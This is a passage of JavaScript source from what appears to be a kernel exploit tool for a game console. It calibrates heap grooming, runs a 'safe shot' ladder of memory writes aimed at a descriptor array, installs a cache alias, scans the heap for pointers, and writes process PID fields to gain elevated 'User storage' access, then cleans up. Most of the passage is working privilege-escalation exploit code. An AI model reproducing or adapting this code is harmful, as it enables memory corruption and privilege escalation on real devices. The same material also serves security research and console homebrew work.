        ctx.runControl.pinCostReference = pin.diagnostics.persistentBytes;
    }

    /*
     * Derive the aim from what this attempt measured, unless a plan already decided it. A
     * safe shot's aim comes from the dose, not from the pin cost, so it is never derived
     * again here. A schedule stays authoritative, because a schedule exists to move the aim
     * on purpose; otherwise the measured pin cost plus one payload piece is the distance, and
     * the configured constant is only the fallback.
     */
    const plannedAim = ctx.attemptState.shotRung !== null && ctx.attemptState.shotRung !== undefined;
    const scheduleArmed = !plannedAim &&
        Array.isArray(ctx.config.MARKER_OFFSET_SCHEDULE) &&
        ctx.config.MARKER_OFFSET_SCHEDULE.length > 0;
    const derivedMarker = scheduleArmed || plannedAim ? null
        : deriveMarkerOffset(pin.diagnostics?.persistentBytes, ctx.config.SLOT_SIZE);

    if (derivedMarker !== null) {
        ctx.config.MARKER_OFFSET = derivedMarker;
        ctx.attemptState.markerOffset = derivedMarker;
        ctx.attemptState.markerSource = "derived";
    } else if (plannedAim) {
        ctx.attemptState.markerSource = "planned";
    } else {
        ctx.attemptState.markerSource = scheduleArmed ? "scheduled" : "fallback";
    }

    await log(formatDirectPinDetails(pin, ctx.config, ctx.attemptState.markerSource));

    const stoppedByUser = ctx.runControl?.stopRequested === true;

    if (stoppedByUser) {
        ctx.attemptState.stoppedByUser = true;
    }

    if (!pin.ok || stoppedByUser) {
        ctx.attemptState.aliasFailureCause = pin.failureReason;
        let stopReason = "The pin did not qualify before the candidate storage; skipping the copy waves.";

        if (stoppedByUser) {
            stopReason = "The user stopped during pin setup; skipping candidate storage and copy waves.";
        }

        await stopWithCleanup(ctx, {
            reason: stopReason,
            workerStateSafe: ctx.workerStateSafe
        });
        return false;
    }

    await log("Pin qualified before the candidate storage.");
    return true;
}

/**
 * Cache-conditioning target for one attempt, read from the per-attempt schedule.
 *
 * A negative entry means the attempt runs without conditioning, which is what the control arm
 * needs. An alternating schedule is what separates the dose from the sequence: adjacent
 * attempts share one boot, so two entries that differ only in this number compare one target
 * against another on a heap that has no other reason to differ.
 */
function resolveConditionTarget(config, attemptNumber) {
    const schedule = config.CONDITION_TARGET_SCHEDULE || [];

    if (!schedule.length) {
        return null;
    }

    const index = (Math.max(1, attemptNumber || 1) - 1) % schedule.length;
    const candidate = schedule[index];

    return Number.isInteger(candidate) && candidate >= 0 ? candidate : null;
}

/**
 * Drain depth for one attempt, read from the per-attempt schedule. An alternating schedule is
 * the only way to compare two depths under one boot: adjacent attempts share the heap, so the
 * pair differs in the dose alone. A scheduled zero is a valid drain-free attempt; invalid
 * entries fall back to DRAIN_MAX_OPENS.
 */
function resolveDrainOpens(config, attemptNumber) {
    const schedule = config.DRAIN_OPENS_SCHEDULE || [];

    if (!schedule.length) {
        return config.DRAIN_MAX_OPENS;
    }

    const index = (Math.max(1, attemptNumber || 1) - 1) % schedule.length;
    const candidate = schedule[index];

    return Number.isInteger(candidate) && candidate >= 0 ? candidate : config.DRAIN_MAX_OPENS;
}

/**
 * Warm-up waves for one attempt, read from the per-attempt schedule. The heap
 * fingerprint drifts between launches and settles inside one, so the schedule exists
 * to compare several warm-up counts against the same state.
 */
function resolveWarmupWaves(config, attemptNumber) {
    const schedule = config.DIRECT_WARMUP_SCHEDULE || [];

    if (!schedule.length) {
        return 0;
    }

    const index = (Math.max(1, attemptNumber || 1) - 1) % schedule.length;

    return schedule[index] || 0;
}

/**
 * The safe shot plan for this run, resolved once.
 *
 * `off` returns null and every aim stays exactly where the configuration puts it. `safe`
 * builds one rung per run size, drops the rungs whose dose the slot budget cannot launch,
 * and keeps the rest in likelihood order. The rungs are independent by construction (each
 * one is a safe dose for its own run size), so the plan never has to compare heaps between
 * attempts; the order only decides which run size is bet on first.
 */
function resolveShotPlan(runControl) {
    if (!runControl) {
        return null;
    }

    if (runControl.shotPlan !== null) {
        return runControl.shotPlan.shots.length ? runControl.shotPlan : null;
    }

    const base = createFspIdentityConfig();

    if (base.SHOT_PLAN_MODE !== "safe" && base.SHOT_PLAN_MODE !== "ladder") {
        runControl.shotPlan = {shots: [], unreachable: [], index: 0};
        return null;
    }

    /*
     * Two rung sources. `safe` picks a dose per run and bets on the run size; `ladder` keeps the
     * dose and climbs the aim, which is the only axis the distances have been measured on. The
     * composition below is the same for both because a rung is always an aim to fire.
     */
    const ladder = base.SHOT_PLAN_MODE === "ladder"
        ? {shots: planAimLadder({guardCount: base.LADDER_GUARD_COUNT,
            maxRunPages: base.LADDER_MAX_RUN_PAGES}), unreachable: []}
        : planSafeShots({maxRunPages: 4, maxGuards: base.SHOT_PLAN_MAX_GUARDS});
    const shots = [];
    const overBudget = [];

    for (const shot of ladder.shots) {
        const composition = planShotComposition({guardCount: shot.guardCount, aim: shot.aim});

        if (!composition) {
            overBudget.push(shot.runPages);
            continue;
        }

        shots.push({...shot, ...composition});
    }

    runControl.shotPlan = {shots: shots,
        unreachable: ladder.unreachable.concat(overBudget), index: 0,
        hold: base.SHOT_PLAN_HOLD_RUNG === true,
        holdAfterHit: base.LADDER_HOLD_AFTER_HIT === true,
        hit: false,
        confirmations: base.SHOT_PLAN_MODE === "ladder"
            ? Math.max(1, base.LADDER_CONFIRM_SHORTS | 0) : 1,
        shorts: 0};

    return shots.length ? runControl.shotPlan : null;
}

/** The rung the current attempt fires, or null when the plan is off or exhausted. */
function currentShot(shotPlan) {
    if (!shotPlan || !Array.isArray(shotPlan.shots)) {
        return null;
    }

    return shotPlan.shots[shotPlan.index] || null;
}

/**
 * Decide what the readback allows next, and name the reason in one line.
 *
 * Only a `short` verdict advances the plan: no primed descriptor moved, so the write stopped
 * below the array, which also proves the run is at least the one this rung targeted. Any other
 * non-hit verdict ends the run, because the next rung aims longer and the array may already be
 * rewritten.
 */
function decideNextShot(runControl, result) {
    const plan = runControl?.shotPlan;

    if (!plan || !plan.shots.length) {
        return null;
    }

    /*
     * The plan decides only on a readback that happened. No readback at all means the copy
     * never installed, which is a step failure the attempt loop already handles: reading it
     * as `unreadable` would stop the run with an array-damage warning the wave does not
     * support.
     */
    if (!result.aliasReadbackState) {
        return null;
    }

    const shot = plan.shots[plan.index];
    const shotLabel = "run " + shot.runPages + " · " + shot.guardCount + " guards · aim 0x" +
        shot.aim.toString(16);
    const verdict = classifyShotVerdict({state: result.aliasReadbackState,
        miss: result.aliasReadbackMiss});

    /*
     * `short` only says the slots the readback primed did not move, and the plan seeds two of ten.
     * A write that landed past them would read exactly the same, so the canary is the second
     * witness: the plan climbs only when both agree the array is untouched. A short readback with
     * a moved canary is a deeper landing, which must stop the ladder, not advance it.
     */
    if (verdict === "short" && hasCanaryDamage(result)) {
        return {action: "abort", message: "Safe shot read back short on run " + shot.runPages +
            ", but the canary moved: the write may have landed past the primed slots. Stopping " +
            "instead of climbing to a longer aim. Reboot the console hard before the next run."};
    }

    const streak = nextShotStreak({shorts: plan.shorts, verdict,
        needed: plan.confirmations === undefined ? 1 : plan.confirmations});

    plan.shorts = streak.shorts;

    /*
     * A hit proves the rung is right, so the streak restarts with it: the next attempt may fire
     * the same aim again without a fresh short.
     */
    if (verdict === "hit") {
        plan.shorts = 0;
        plan.hit = true;
    }

    /*
     * A rung that has hit is held through a later short. The hit proves the run size; the
     * short means the layout moved or the attempt was unlucky, and climbing would point the
     * next aim at a longer run than the one the hit proved. Holding keeps the retry on the
     * proven aim instead.
     */
    if (verdict === "short" && plan.holdAfterHit === true && plan.hit === true) {
        return {action: "hold", message: "Safe shot read back short on " + shotLabel +
            ": the rung already hit, so it is held instead of climbing to a longer aim."};
    }

    const decision = advanceShotPlan({shots: plan.shots, index: plan.index, verdict});

    if (decision.action === "advance") {
        if (!streak.confirmed && plan.shorts > 0) {
            return {action: "hold", message: "Safe shot read back short on " + shotLabel +
                " (" + plan.shorts + "/" + (plan.confirmations || 1) + " confirmations): the rung stays until the short repeats, because one attempt is one measurement and the layout can move between them."};
        }

        if (plan.hold === true) {
            return {action: "hold", message: "Safe shot read back short on " + shotLabel +
                ": held for the bench, the next attempt fires the same rung."};
        }

        /*
         * The counter is per rung: the shorts that confirmed this rung say nothing about the
         * rung above, which has to read short twice on its own. Carried across the climb, the
         * count confirmed the next rung with its first short, so every rung after the first
         * got one attempt instead of two.
         */
        plan.index = decision.index;
        plan.shorts = 0;
        const next = decision.shot;

        return {action: "advance", message: "Safe shot read back short on " + shotLabel +
            ": the array is intact, so the next attempt targets run " + next.runPages + " with " +
            next.guardCount + " guards at aim 0x" + next.aim.toString(16) + "."};
    }

    if (decision.action === "stop") {
        return {action: "stop", message: "Safe shot read back short on " + shotLabel +
            " and no rung is left: every planned shape missed, so the wave stopped instead of " +
            "aiming longer. State is safe to restart."};
    }

    if (decision.action === "abort") {
        return {action: "abort", message: "Safe shot readback is " + verdict + " on " + shotLabel +
            ": the copy may have entered the descriptor array, so the run stops here instead of " +
            "firing a longer aim. Reboot the console hard (hold power 15 seconds) before the next run."};
    }

    return null;
}

/**
 * Whether the canary saw damage this attempt.
 *
 * The canary is read on every copy wave and is the only witness that survives a write landing
 * beyond the two descriptors the readback compares. Any flip, type change or failed read counts.
 */
function hasCanaryDamage(result) {
    return (Number(result.canaryFlipWaves) > 0) ||
        (Number(result.canaryTypeFlipWaves) > 0) ||
        (Number(result.canaryReadFailWaves) > 0);
}

/** One line naming the rung this attempt fires, and the runs the plan cannot reach. */
function formatShotRung(shot, plan) {
    let text = "Safe shot " + (plan.index + 1) + "/" + plan.shots.length + ": run " +
        shot.runPages + " · " + shot.guardCount + " guards (slots " + shot.guardRoles.join(",") +
        ") · aim 0x" + shot.aim.toString(16) + " · payload 0x" + shot.payloadBytes.toString(16) +
        " · " + shot.fragmentRoles.length + " path pieces";

    if (plan.unreachable.length) {
        text += " · no safe rung for run " + plan.unreachable.join(",") + " at this guard budget";
    }

    return text;
}

/**
 * Marker offset for one attempt, read from the per-attempt schedule. Calibration needs one
 * attempt per candidate offset: an alias hit requires the aim and the array distance to
 * differ by a whole number of 0x90 descriptors, and a 0x600 chunk step is not a multiple
 * of 0x90, so two aim points cannot bracket each other.
 */
function resolveMarkerOffset(config, attemptNumber) {
    const schedule = config.MARKER_OFFSET_SCHEDULE || [];

    if (!schedule.length) {
        return config.MARKER_OFFSET;
    }

    const index = (Math.max(1, attemptNumber || 1) - 1) % schedule.length;
    const candidate = schedule[index];

    return Number.isSafeInteger(candidate) ? candidate : config.MARKER_OFFSET;
}

/**
 * Report what the pin wave measured, not just whether it passed. The cost is the
 * dominant term of the marker offset, and the two window figures say how much slack
 * the race had: a console reporting a different cost or a thin slack is a different
 * target profile, not a different offset.
 */
function formatDirectPinDetails(pin, config, markerSource) {
    const diagnostics = pin.diagnostics || {};
    let text = "Pin: waves=" + pin.pinWaves + " · warmup=" + (pin.warmupWaves || 0) +
        " · arm=" + (config.PIN_PHASE || "base") +
        " · qualified=" + (pin.pinFirstWaveQualified ? "yes" : "no") +
        " · marker=0x" + Number(config.MARKER_OFFSET || 0).toString(16) +
        " (" + (markerSource || "fallback") + ")";

    if (Number.isFinite(diagnostics.persistentBytes)) {
        text += " · cost=" + diagnostics.persistentBytes + "B";

        if (diagnostics.learned === true) {
            text += " (learned; the configured " + diagnostics.priorBytes + "B was a prior)";
        } else if (diagnostics.pending === true) {
            text += " (first sample; the next pin wave has to reproduce it)";
        } else {
            text += " (expected " + diagnostics.expectedBytes + "B)";
        }
    }

    if (Number.isFinite(diagnostics.startOffsetUs) && Number.isFinite(diagnostics.endMarginUs)) {
        text += " · window: canary=" + (diagnostics.windowOk ? "contained" : "not-contained") +
            " (start+" + Math.round(diagnostics.startOffsetUs) +
            "µs, slack+" + Math.round(diagnostics.endMarginUs) + "µs)";
    }

    /*
     * Measured beside the canary, never gated on: the pin window is what a shortened canary
     * would shrink, so the two references have to be compared before either one moves.
     */
    if (diagnostics.bottleneckWindowMeasured) {
        text += " · bottleneck=" + (diagnostics.bottleneckWindowOk ? "contained" : "not-contained") +
            " (start+" + Math.round(diagnostics.bottleneckStartOffsetUs) +
            "µs, slack+" + Math.round(diagnostics.bottleneckEndMarginUs) + "µs)";
    } else {
        text += " · bottleneck=unmeasured";
    }

    /* The heap state that enters the copy phase, taken after the last analysed wave. */
    text += " · state=" + formatHeapCounter(heapCounterAt(pin.stateAfter, 3)) +
        " · c9=" + formatHeapCounter(heapCounterAt(pin.stateAfter, 9));

    if (!pin.ok) {
        text += " · " + (pin.failureReason || "pin-not-qualified");
    }

    return text;
}

/** S14: copy the candidate into the cache alias, then read back through the alias to prove it holds. */
async function installAliasPhase(ctx, aliasSource) {
    const {attemptState, config, helpers, handles} = ctx;

    if (isVerboseLogging()) {
        await verboseLog("======== ATTEMPT " + (ctx.runControl?.currentAttempt || 0) +
            " DIRECT ALIAS ========");
    }

    await logHeapStateBeforeAlias(ctx);
    await log("Installing the memory alias...");

    const aliasStartedAt = Date.now();

    ctx.workerStateSafe = false;
    attemptState.candidateCacheRetirementRequired = true;
    attemptState.cacheRetirementVerified = false;
    attemptState.aliasAttempted = true;

    /*
     * Build the copy bag before the alias step, which reads its packet and wave
     * resources from it. Once the waves have run, the copy results are stamped
     * back into that same bag.
     */
    ctx.addressCopy = buildAddressCopy(ctx, aliasSource);

    const alias = await installCacheAlias({
        config,
        helpers,
        copy: ctx.addressCopy,
        waveState: {
            wavesJoined: aliasSource.wavesJoined || 0,
            wavesStarted: aliasSource.wavesStarted || 0,
            workerStateSafe: aliasSource.workerStateSafe === true
        },
        candidateHandle: ctx.candidate.candidateHandle,
        primeHex: ctx.candidate.primeHex,
        controlHex: ctx.candidate.controlHex,
        candidateReadPending: ctx.candidate.candidateReadPending === true,
        candidateReadBuf: ctx.packets?.candidateReadBuf || 0,
        renamePathBuffers: ctx.renamePathBuffers,
        reportProgress: log,
        shouldStop: () => ctx.runControl?.stopRequested === true
    });

    const aliasElapsedMs = Date.now() - aliasStartedAt;

    ctx.alias = alias;
    ctx.workerStateSafe = alias?.workerStateSafe === true;

    /* The in-wave read produces the prime bytes after S13, so cleanup has to read them here. */
    if (alias?.primeHex) {
        ctx.candidate.primeHex = alias.primeHex;
    }

    attemptState.aliasStepsCompleted = alias?.copyStepsCompleted || 0;
    attemptState.aliasFailureCause = alias?.copyFailureReason || null;
    attemptState.copyWaves = alias?.copyWavesTotal || 0;
    attemptState.canaryFlipWaves = alias?.canaryFlipWaves ?? null;
    attemptState.canaryTypeFlipWaves = alias?.canaryTypeFlipWaves ?? null;
    attemptState.canaryReadFailWaves = alias?.canaryReadFailWaves ?? null;
    attemptState.copyEndState = alias?.copyEndState || null;
    attemptState.attemptWaves = alias?.wavesJoined || 0;
    attemptState.copyGroupDelta = alias?.copyGroupDelta ?? null;
    handles.pinHandle = alias?.pinHandle || handles.pinHandle || 0;
    stampAliasResults(ctx.addressCopy, alias);

    await log(createAliasStatusMessage(alias));
    await verboseLog(formatAliasResult(alias) +
        formatAliasTiming(aliasElapsedMs));

    if (alias?.stoppedByUser || ctx.runControl?.stopRequested) {
        attemptState.stoppedByUser = true;
        await stopWithCleanup(ctx, {
            reason: "Stopped by user during memory alias after the current wave; remaining copy steps were skipped.",
            candidateCacheNeedsRetirement:
                Boolean(alias?.candidateCacheNeedsRetirement),
            workerStateSafe: alias?.workerStateSafe === true
        });
        return false;
    }

    if (!await confirmAliasReadback(ctx, alias)) {
        return false;
    }

    if (!alias?.ok || !alias.aliasInstalled) {
        await stopWithCleanup(ctx, {
            reason: "Cache alias installation was incomplete; skipping memory search and address qualification.",
            candidateCacheNeedsRetirement:
                Boolean(alias?.candidateCacheNeedsRetirement),
            workerStateSafe: alias?.workerStateSafe === true
        });
        return false;
    }

    return true;
}

/** S15 to S17: open the release neighbors, snapshot the heap, then look for the pointer changes. */
async function runPointerSearchPhase(ctx) {
    const {config, helpers, handles} = ctx;

    await log("Preparing memory search...");

    const releaseSetup = await prepareReleaseNeighbors({
        aliasInstalled: ctx.alias.aliasInstalled,
        candidateHandle: handles.candidateHandle,
        config, copyStepsCompleted: ctx.alias.copyStepsCompleted,
        rootSession: handles.rootSession
    });

    if (!releaseSetup?.ok) {
        await log("Could not prepare memory search.");
        await stopWithCleanup(ctx, {
            reason: "Neighbor storage setup failed; skipping heap and address scans.",
            candidateCacheNeedsRetirement:
                Boolean(ctx.alias.candidateCacheNeedsRetirement),
            workerStateSafe: ctx.addressCopy.workerStateSafe
        });
        return false;
    }

    handles.extraStorages = releaseSetup.extraStorages || [];

    if (!releaseSetup.eligible) {
        await log("Memory search is unavailable.");
        await stopWithCleanup(ctx, {
            reason: "Neighbor scan is ineligible; skipping heap snapshot, pointer search, address qualification and promotion.",
            candidateCacheNeedsRetirement:
                Boolean(ctx.alias.candidateCacheNeedsRetirement),
            workerStateSafe: ctx.addressCopy.workerStateSafe
        });
        return false;
    }

    await log("Memory search is ready.");
    await verboseLog(formatReleaseSetupDetails(releaseSetup));
    ctx.attemptState.aliasProbe = {...ctx.attemptState.aliasProbe,
        afterStorages: probeAliasSlotZero(ctx)};
    await log("Capturing a memory snapshot...");

    const baseline = await captureReleaseBaseline({
        config, candidateHandle: handles.candidateHandle,
        primeHex: ctx.candidate.primeHex, helpers
    });

    if (!baseline?.snapshotOk) {
        await log("Memory snapshot could not be verified.");
        await verboseLog(formatBaselineFailureDetails(baseline));

        await stopWithCleanup(ctx, {
            reason: "The memory snapshot did not pass its readback checks; skipping the memory scan.",
            candidateCacheNeedsRetirement:
                Boolean(ctx.alias.candidateCacheNeedsRetirement),
            workerStateSafe: ctx.addressCopy.workerStateSafe
        });
        return false;
    }

    await log("Memory snapshot captured.");
    ctx.attemptState.aliasProbe = {...ctx.attemptState.aliasProbe,
        afterCapture: probeAliasSlotZero(ctx)};
    await log(formatAliasProbeLine(ctx.attemptState.aliasProbe));
    await log("Searching memory for candidates...");

    const release = await releaseNeighborsAndFindPointers({
        config, candidateHandle: handles.candidateHandle,
        primeHex: ctx.candidate.primeHex,
        extraStorages: releaseSetup.extraStorages,
        baseline, helpers
    });

    handles.extraStorages = release?.extraStorages ||
        releaseSetup.extraStorages || [];

    /*
     * The sweep closes one neighbour per round, so it can evict the descriptor the alias
     * lives in. Retrying the sweep without redoing the copy only works if the alias is still
     * there afterwards, and this is the value that says so.
     */
    ctx.attemptState.aliasProbe = {...ctx.attemptState.aliasProbe,
        afterSweep: probeAliasSlotZero(ctx)};
    await log("Alias probe after sweep: " + ctx.attemptState.aliasProbe.afterSweep + ".");

    await logPointerSearchVerdict(release);

    if (!release?.ok) {
        await stopWithCleanup(ctx, {
            reason: "Pointer scan failed; skipping address qualification and promotion.",
            candidateCacheNeedsRetirement:
                Boolean(ctx.alias.candidateCacheNeedsRetirement),
            workerStateSafe: ctx.addressCopy.workerStateSafe
        });
        return false;
    }

    if (!release.pointerCandidates?.length) {
        await stopWithCleanup(ctx, {
            reason: "No qualified pointer candidates; skipping address qualification and promotion.",
            candidateCacheNeedsRetirement:
                Boolean(ctx.alias.candidateCacheNeedsRetirement),
            workerStateSafe: ctx.addressCopy.workerStateSafe
        });
        return false;
    }

    ctx.release = release;
    return true;
}

/** S18 and S19: qualify the address plan, then prove the root identity by reading it back. */
async function qualifyAddressPhase(ctx) {
    const {config, helpers, handles} = ctx;

    await log("Verifying the memory address...");

    const addressStartedAt = Date.now();

    ctx.workerStateSafe = false;

    const address = await qualifyAddressPlan({
        config, helpers, addressCopy: ctx.addressCopy,
        aliasInstalled: ctx.alias.aliasInstalled,
        candidateHandle: handles.candidateHandle,
        collectTimingProfile: true,
        reportProgress: reportAddressProgress,
        shouldStop: () => ctx.runControl?.stopRequested === true,
        pointerCandidates: ctx.release.pointerCandidates,
        primeHex: ctx.candidate.primeHex,
        rootSession: handles.rootSession,
        savedHandle: handles.savedHandle,
        storageHandle: handles.storageHandle
    });

    const addressElapsedMs = Date.now() - addressStartedAt;
    const readyForPromotion = hasVerifiedAddressPlan(address);

    ctx.address = address;
    ctx.workerStateSafe = address?.addressCopy?.workerStateSafe === true;

    if (readyForPromotion) {
        await log("MEMORY ADDRESS VERIFIED");
    } else {
        await log(createAddressFailureMessage(address));
    }

    for (const message of formatAddressResults(address, addressElapsedMs)) {
        await verboseLog(message);
    }

    handles.domainSession = address.domainSession;
    ctx.addressCopy = address?.addressCopy || ctx.addressCopy;

    if (ctx.runControl?.stopRequested) {
        ctx.attemptState.stoppedByUser = true;
        await stopWithCleanup(ctx, {
            reason: "Stopped by user during address qualification after the current wave; remaining scans were skipped.",
            candidateCacheNeedsRetirement:
                Boolean(ctx.addressCopy?.candidateCacheNeedsRetirement),
            workerStateSafe: ctx.addressCopy?.workerStateSafe === true,
            domainSession: address.domainSession
        });
        return false;
    }

    if (!readyForPromotion) {
        await stopWithCleanup(ctx, {
            reason: "Address or root identity was not fully verified; PID promotion was skipped.",
            candidateCacheNeedsRetirement:
                Boolean(ctx.addressCopy?.candidateCacheNeedsRetirement),
            workerStateSafe: ctx.addressCopy?.workerStateSafe === true,
            domainSession: address.domainSession
        });
        return false;
    }

    return true;
}

/**
 * S20: write the PID fields and prove User storage access. A retained promotion
 * keeps its endpoint open, so this phase takes the light cleanup path and skips
 * the full retirement.
 */
async function promotePidOne(ctx) {
    const {attemptState, config, helpers, handles} = ctx;
    const address = ctx.address;

    if (config.BENCH_STOP_AFTER !== "pre-promotion") {
        await log("Checking access to user storage...");
    }

    ctx.workerStateSafe = false;

    const promotion = await runPromotionStep({
        config, addressPlan: address.addressPlan,
        addressCopy: address.addressCopy,
        addressReadVerified: address.addressReadVerified,
        candidateHandle: handles.candidateHandle,
        domainSession: handles.domainSession,
        helpers, rootStageVerified: address.rootStageVerified,
        verifiedIdentityTargets: address.verifiedIdentityTargets,
        workerStateSafe: address.addressCopy.workerStateSafe
    });

    const outcome = promotion?.promotionOutcome || {};

    ctx.promotion = promotion;
    ctx.workerStateSafe = promotion?.workerStateSafe === true;
    ctx.addressCopy = promotion?.addressCopy || address.addressCopy;
    recordPromotionOutcome(attemptState, promotion);

    if (outcome.prePromotionMode) {
        let status = "Pre-promotion diagnostic stopped before checks passed; no PID writes; User access untested.";

        if (outcome.prePromotionVerified) {
            status = "Pre-promotion checks passed; no PID writes; User access untested.";
        }

        await log(status);
    } else {
        await log(createPermissionMessage(attemptState.permissionProven));
    }

    await verboseLog(formatPromotionResult(promotion, address, handles));

    if (!outcome.promotionRetained) {
        return true;
    }

    await beginCleanupLog(attemptState);
    ctx.cleanupAttempted = true;

    const lightCleanup = await cleanupScratchAndHandles({
        SCRATCH_DIR: ctx.scratch.SCRATCH_DIR,
        auxiliaryStorageHandle: handles.auxiliaryStorageHandle,
        candidateCacheNeedsRetirement: false,
        candidateCacheRetired: false,
        prePinGroups: handles.prePinGroups || [],
        pktBuf: ctx.pktBuf,
        retainedEndpointActive: true,
        domainSession: handles.domainSession,
        drainStorages: handles.drainStorages,
        keepDomainSessionOpen: true,
        extentTriggerHandle: handles.extentTriggerHandle,
        extraStorages: handles.extraStorages,
        pinHandle: handles.pinHandle,
        rootClones: handles.rootClones,
        rootSession: handles.rootSession,
        saveClones: handles.saveClones,
        savedHandle: handles.savedHandle,
        storageHandle: handles.storageHandle,
        temporaryHandle: 0,
        triggerHandle: handles.triggerHandle,
        workerStateSafe: promotion.workerStateSafe
    });

    attemptState.promotionRetained = true;
    attemptState.retainedEndpointActive = true;
    attemptState.workersQuiesced = promotion.workerStateSafe === true;
    attemptState.lightCleanupVerified = Boolean(lightCleanup.cleanupVerified &&
        outcome.contentFsHandleClosed !== false &&
        outcome.contentFsDomainObjectClosed !== false);
    attemptState.workerStateSafe = lightCleanup.workerStateSafe;
    attemptState.primaryCleanupAttempted = lightCleanup.attempted === true;
    attemptState.primaryCommitVerified =
        lightCleanup.commitTransport === 0 && lightCleanup.commitResult === 0;
    attemptState.primaryScratchCleanupVerified =
        lightCleanup.attempted === true &&
        lightCleanup.deleteTransport === 0 && lightCleanup.deleteResult === 0 &&
        lightCleanup.commitTransport === 0 && lightCleanup.commitResult === 0;
    attemptState.primaryHandlesClosed = Boolean(lightCleanup.attempted === true &&
        lightCleanup.handlesClosed === lightCleanup.expectedHandles &&
        (lightCleanup.closeErrors || []).length === 0);

    ctx.workerStateSafe = lightCleanup.workerStateSafe;

    await verboseLog(formatCleanupResult(lightCleanup,
                                         lightCleanup.workerStateSafe));
    return false;
}

/** S21 and S22: retire the candidate cache, close every remaining handle, and record the final verdict. */
async function retireAndRunFinalCleanup(ctx) {
    const {attemptState, handles, helpers} = ctx;
    const promotion = ctx.promotion;

    await beginCleanupLog(attemptState);

    ctx.workerStateSafe = false;
    attemptState.workersQuiesced = false;

    const retired = await retireCandidateCacheAndClose({
        helpers, addressCopy: ctx.addressCopy,
        candidateCacheNeedsRetirement:
            Boolean(attemptState.candidateCacheRetirementRequired ||
            ctx.addressCopy.candidateCacheNeedsRetirement),
        candidateHandle: handles.candidateHandle,
        rootSession: handles.rootSession,
        retireRetainedEndpoint: promotion.retireRetainedEndpoint,
        workerStateSafe: promotion.workerStateSafe
    });

    attemptState.workersQuiesced = retired?.workersQuiesced === true;
    attemptState.retainedEndpointActive =
        Boolean(retired?.addressCopy?.retainedEndpointActive);

    ctx.workerStateSafe = retired?.workerStateSafe === true;
    ctx.addressCopy = retired?.addressCopy || ctx.addressCopy;

    await verboseLog(formatRetirementResult(retired));
    handles.candidateHandle = retired.candidateHandle;
    ctx.cleanupAttempted = true;

    const cleanup = await cleanupScratchAndHandles({
        SCRATCH_DIR: ctx.scratch.SCRATCH_DIR,
        auxiliaryStorageHandle: handles.auxiliaryStorageHandle,
        candidateCacheNeedsRetirement:
            Boolean(attemptState.candidateCacheRetirementRequired ||
            retired.addressCopy.candidateCacheNeedsRetirement),
        candidateCacheRetired: retired.candidateCacheRetired,
        prePinGroups: handles.prePinGroups || [],
        pktBuf: ctx.pktBuf,
        retainedEndpointActive: retired.addressCopy.retainedEndpointActive,
        domainSession: handles.domainSession,
        drainStorages: handles.drainStorages,
        extentTriggerHandle: handles.extentTriggerHandle,
        extraStorages: handles.extraStorages,
        pinHandle: handles.pinHandle,
        rootClones: handles.rootClones,
        rootSession: handles.rootSession,
        saveClones: handles.saveClones,
        savedHandle: handles.savedHandle,
        storageHandle: handles.storageHandle,
        temporaryHandle: 0,
        triggerHandle: handles.triggerHandle,
        workerStateSafe: retired.workerStateSafe
    });

    await verboseLog(formatCleanupResult(cleanup, retired.workerStateSafe));
    recordCleanupState(attemptState, {retired, cleanup},
                       retired.workerStateSafe,
                       Boolean(retired.addressCopy?.candidateCacheNeedsRetirement));
}

// ----- Stop-and-cleanup orchestration -----

/**
 * The guarded cleanup every failure path runs through. It retires the candidate
 * cache while a handle is still open, deletes `save:/hole`, closes the remaining
 * handles, and records the verdict on the attempt.
 */
async function stopWithCleanup(ctx, {
    reason,
    addressCopy = null,
    candidateCacheNeedsRetirement = false,
    workerStateSafe = true,
    domainSession = null
}) {
    const {attemptState, helpers, handles, scratch} = ctx;

    ctx.cleanupAttempted = true;
    await beginCleanupLog(attemptState);

    /*
     * A worker may still hold its buffers when cleanup throws, so the allocation
     * scope stays alive until the guarded fallback cleanup has finished.
     */
    attemptState.workersQuiesced = false;

    await verboseLog("Stopping reason: " + reason);

    const requestedAddressCopy = addressCopy || ctx.addressCopy;
    const retirementRequested = candidateCacheNeedsRetirement ||
        attemptState.candidateCacheRetirementRequired;

    let retired = {
        addressCopy: requestedAddressCopy,
        candidateHandle: handles?.candidateHandle || 0,
        candidateCacheRetired: Boolean(requestedAddressCopy?.candidateCacheRetired),
        workerStateSafe: Boolean(workerStateSafe),
        workersQuiesced: Boolean(workerStateSafe)
    };

    if (retired.candidateHandle) {
        retired = await retireCandidateCacheAndClose({
            helpers, addressCopy: requestedAddressCopy,
            candidateCacheNeedsRetirement: retirementRequested ||
                Boolean(requestedAddressCopy?.candidateCacheNeedsRetirement),
            candidateHandle: retired.candidateHandle,
            rootSession: handles?.rootSession || 0,
            retireRetainedEndpoint: null,
            workerStateSafe: Boolean(workerStateSafe)
        });
        await verboseLog(formatRetirementResult(retired));
    }

    const finalAddressCopy = retired.addressCopy || requestedAddressCopy || {};
    const finalWorkerStateSafe = Boolean(retired.workerStateSafe ?? workerStateSafe);

    const cleanup = await cleanupScratchAndHandles({
        SCRATCH_DIR: scratch?.SCRATCH_DIR,
        auxiliaryStorageHandle: handles?.auxiliaryStorageHandle || 0,
        candidateCacheNeedsRetirement: retirementRequested ||
            Boolean(finalAddressCopy.candidateCacheNeedsRetirement),
        candidateCacheRetired: Boolean(retired.candidateCacheRetired ||
            finalAddressCopy.candidateCacheRetired),
        prePinGroups: handles?.prePinGroups || [],
        pktBuf: ctx.pktBuf,
        retainedEndpointActive: Boolean(finalAddressCopy.retainedEndpointActive),
        domainSession: domainSession || handles?.domainSession || null,
        extentTriggerHandle: handles?.extentTriggerHandle || 0,
        drainStorages: handles?.drainStorages || [],
        extraStorages: handles?.extraStorages || [],
        pinHandle: handles?.pinHandle || 0,
        rootClones: handles?.rootClones || [],
        rootSession: handles?.rootSession || 0,
        saveClones: handles?.saveClones || [],
        savedHandle: handles?.savedHandle || 0,
        storageHandle: handles?.storageHandle || 0,
        temporaryHandle: getTemporaryHandleForCleanup(handles),
        triggerHandle: handles?.triggerHandle || 0,
        workerStateSafe: finalWorkerStateSafe
    });

    await verboseLog(formatCleanupResult(cleanup, finalWorkerStateSafe));
    recordCleanupState(attemptState, {retired, cleanup}, workerStateSafe,
                       Boolean(retirementRequested ||
            addressCopy?.candidateCacheNeedsRetirement));
}

// ----- Pipeline state helpers -----

/**
 * Everything a single attempt builds, named once. `handles` is filled in place
 * instead of being rebuilt with a spread, so every phase sees the same object.
 */
function createAttemptContext({attemptState, config, helpers, runControl}) {
    return {
        address: null,
        addressCopy: null,
        alias: null,
        attemptState,
        buffers: null,
        candidate: null,
